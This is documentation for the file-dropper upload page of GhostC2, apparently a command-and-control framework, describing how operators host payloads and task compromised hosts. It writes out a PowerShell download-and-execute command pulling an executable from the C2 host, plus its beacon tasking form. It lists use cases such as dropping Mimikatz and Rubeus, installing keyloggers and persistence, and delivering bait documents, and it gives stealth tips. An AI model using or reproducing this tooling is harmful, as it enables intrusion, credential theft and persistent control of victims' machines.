# Uploads Page (File Dropper Module)

The **Uploads page** in GhostC2 allows operators to upload arbitrary files (e.g., executables, scripts, zip payloads) to the C2 server and receive a pre-generated drop command to deploy them to compromised hosts.

---

## 🔗 Location

**Route:** `/upload`  
**File:** `server/templates/upload.html`  
**Access:** Must be logged in as an operator

---

## 📤 Features

- Upload any file to `public/payloads/`
- Auto-generate a PowerShell drop command
- Copy-to-clipboard buttons for:
  - Drop command
  - Beacon task format

---

## 📁 Upload Destination

Uploaded files are saved in:

```
/GhostC2/public/payloads/<filename>
```

These are accessible over HTTP:
```
http://<your-c2-host>/payloads/<filename>
```

---

## 🧪 Beacon Command Example

```powershell
Invoke-WebRequest http://<c2-host>/payloads/tool.exe -OutFile tool.exe; Start-Process tool.exe
```

GhostC2 also displays this formatted for tasking:
```bash
add_task [hostname] Invoke-WebRequest http://<c2-host>/payloads/tool.exe -OutFile tool.exe; Start-Process tool.exe
```

---

## 📦 Use Cases

- Drop post-ex tools (Mimikatz, Rubeus, DLLs)
- Deploy persistence installers or keyloggers
- Distribute updates to existing payloads
- Deliver decoy files or bait documents

---

## 🛡 Config Safety

GhostC2 uses a `config.json` file to store your server IP/domain:
```json
{
  "c2_host": "http://localhost:8080"
}
```

This file is ignored by Git. Users can copy and customize `config.example.json`.

---

## 💡 Tips

- Use `.gitignore` to avoid committing real payloads
- Use the `.keep` file trick to track empty folders
- Serve payloads over HTTPS for stealth in real deployments

---

## 🛠 Related Files

| File | Purpose |
|------|---------|
| `server/app.py` | Defines `/upload` route |
| `server/templates/upload.html` | Upload form + output |
| `public/payloads/` | File hosting dir |
| `config.example.json` | Safe default config |

---

GhostC2 File Dropper makes post-ex deployment fast, clean, and fully operator-controlled.
